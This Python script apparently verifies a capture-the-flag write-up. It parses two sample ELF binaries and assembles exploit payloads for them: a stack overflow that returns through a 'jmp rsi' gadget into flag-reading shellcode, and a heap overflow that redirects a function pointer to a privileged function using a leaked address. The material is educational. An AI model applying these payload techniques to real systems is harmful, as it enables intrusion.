#!/usr/bin/env python3
"""Static checks of the two sample binaries and of the shellcode, with the standard library only (no Linux, no gcc, no objdump needed).
It reads the ELF structures itself and checks the facts that the write-up relies on, and it models the two overflows byte by byte.
usage: python3 verify_samples.py <samples folder>"""
import struct, sys, os

def elf(path):
    d = open(path, 'rb').read()
    assert d[:4] == b'\x7fELF' and d[4] == 2 and d[5] == 1, 'not a 64-bit little-endian ELF'
    e_type, _, _, e_entry, e_phoff, e_shoff = struct.unpack_from('<HHIQQQ', d, 16)
    e_phentsize, e_phnum, e_shentsize, e_shnum, e_shstrndx = struct.unpack_from('<HHHHH', d, 54)
    ph = []
    for i in range(e_phnum):
        p_type, p_flags, p_off, p_vaddr, _, p_filesz, p_memsz, _ = struct.unpack_from('<IIQQQQQQ', d, e_phoff + i * e_phentsize)
        ph.append(dict(type=p_type, flags=p_flags, off=p_off, vaddr=p_vaddr, filesz=p_filesz, memsz=p_memsz))
    sh = []
    for i in range(e_shnum):
        n, t, fl, addr, off, size, link, info, al, es = struct.unpack_from('<IIQQQQIIQQ', d, e_shoff + i * e_shentsize)
        sh.append(dict(name=n, type=t, off=off, size=size, link=link, entsize=es))
    syms = {}
    for s in sh:
        if s['type'] == 2:                                        # SHT_SYMTAB
            strtab = sh[s['link']]
            for k in range(s['size'] // 24):
                st_name, st_info, _, _, st_value, _ = struct.unpack_from('<IBBHQQ', d, s['off'] + k * 24)
                if st_name:
                    a = strtab['off'] + st_name; syms[d[a:d.index(b'\0', a)].decode()] = st_value
    return dict(data=d, type=e_type, entry=e_entry, ph=ph, syms=syms)

def vaddr_to_bytes(E, vaddr, n):
    for p in E['ph']:
        if p['type'] == 1 and p['vaddr'] <= vaddr < p['vaddr'] + p['filesz']:
            o = p['off'] + vaddr - p['vaddr']; return E['data'][o:o + n]
    raise ValueError(hex(vaddr))

def gnu_stack(E):
    f = [p['flags'] for p in E['ph'] if p['type'] == 0x6474e551][0]
    return ('R' if f & 4 else '-') + ('W' if f & 2 else '-') + ('E' if f & 1 else '-')

folder = sys.argv[1]
print('== tide_monitor')
T = elf(os.path.join(folder, 'tide_monitor'))
print('ELF type     :', {2: 'EXEC (no PIE)', 3: 'DYN (PIE)'}[T['type']], '  has a dynamic segment:', any(p['type'] == 2 for p in T['ph']), '(False means statically linked)')
print('GNU_STACK    :', gnu_stack(T))
print('symbols      : _calibration_stub = %#x, handle_upload = %#x' % (T['syms']['_calibration_stub'], T['syms']['handle_upload']))
gadget = vaddr_to_bytes(T, 0x40018d, 2).hex(' ')
print('bytes at 0x40018d:', gadget, ' (ff e6 is jmp rsi):', gadget == 'ff e6')
code = vaddr_to_bytes(T, T['syms']['handle_upload'], 0x40)
print('sub rsp,0x100 (48 81 ec 00 01 00 00) at handle_upload:', code[:7].hex(' ') == '48 81 ec 00 01 00 00')
print('mov edx,0x120 (ba 20 01 00 00) present              :', b'\xba\x20\x01\x00\x00' in code)
print('cmp eax,0x45474550 (3d 50 45 47 45) present           :', b'\x3d\x50\x45\x47\x45' in T['data'])
print('0x45474550 as bytes in memory order:', struct.pack('<I', 0x45474550))
print('overflow     : read %#x into a %#x buffer = %d bytes too many' % (0x120, 0x100, 0x120 - 0x100))
sc = open(os.path.join(folder, 'shellcode.bin'), 'rb').read()
path = b'/home/ctf/flag.txt\0'
print('shellcode    : %d bytes, ends with the path %r: %s' % (len(sc), path, sc.endswith(path)))
disp = struct.unpack_from('<i', sc, 3)[0]
print('lea rdi,[rip+disp] = 48 8d 3d + disp %#x -> points to offset %d = start of the path (%d): %s' % (disp, 7 + disp, len(sc) - len(path), 7 + disp == len(sc) - len(path)))
payload = sc + b'\x90' * (0x100 - len(sc)) + struct.pack('<Q', 0x40018d)
print('payload      : %d shellcode + %d NOP = %#x, then the return address: total %#x bytes, address bytes %s' % (len(sc), 0x100 - len(sc), 0x100, len(payload), payload[0x100:].hex(' ')))
assert gadget == 'ff e6' and len(payload) == 0x108

print('\n== heap_schleuse')
H = elf(os.path.join(folder, 'heap_schleuse'))
print('ELF type     :', {2: 'EXEC (no PIE)', 3: 'DYN (PIE)'}[H['type']], '  has a dynamic segment:', any(p['type'] == 2 for p in H['ph']))
a, b = H['syms']['print_cage_status'], H['syms']['supervisor_panel']
print('symbols      : print_cage_status = %#x, supervisor_panel = %#x, delta = %#x (image 08: 0x36)' % (a, b, b - a))
assert b - a == 0x36
print('struct       : name 0x20, note 0x18, fn at +%#x; the note is %#x bytes, so %d bytes of padding reach fn' % (0x20 + 0x18, 0x18, 0x18))
leak = 0x55c78674b2e9                                           # the leak printed in image 09
sup = leak + (b - a)
print('leak %#x + delta = %#x (image 09: 0x55c78674b31f): %s' % (leak, sup, sup == 0x55c78674b31f))
buf = b'A' * 0x18 + struct.pack('<Q', sup)
copied = buf.index(b'\0')                                       # strlen(buf): the upper two bytes of the address are NUL
print('payload %d bytes, but strlen stops at the first NUL (%d): memcpy copies %d bytes = 24 + 6' % (len(buf), copied, copied))
fn_before = struct.pack('<Q', leak); fn_after = bytearray(fn_before); fn_after[:copied - 0x18] = buf[0x18:copied]
print('the old pointer already has two NUL bytes on top (%s), so the 6 copied bytes give the full address: %#x' % (fn_before[6:].hex(' '), struct.unpack('<Q', bytes(fn_after))[0]))
assert struct.unpack('<Q', bytes(fn_after))[0] == sup
print('\nall checks passed')
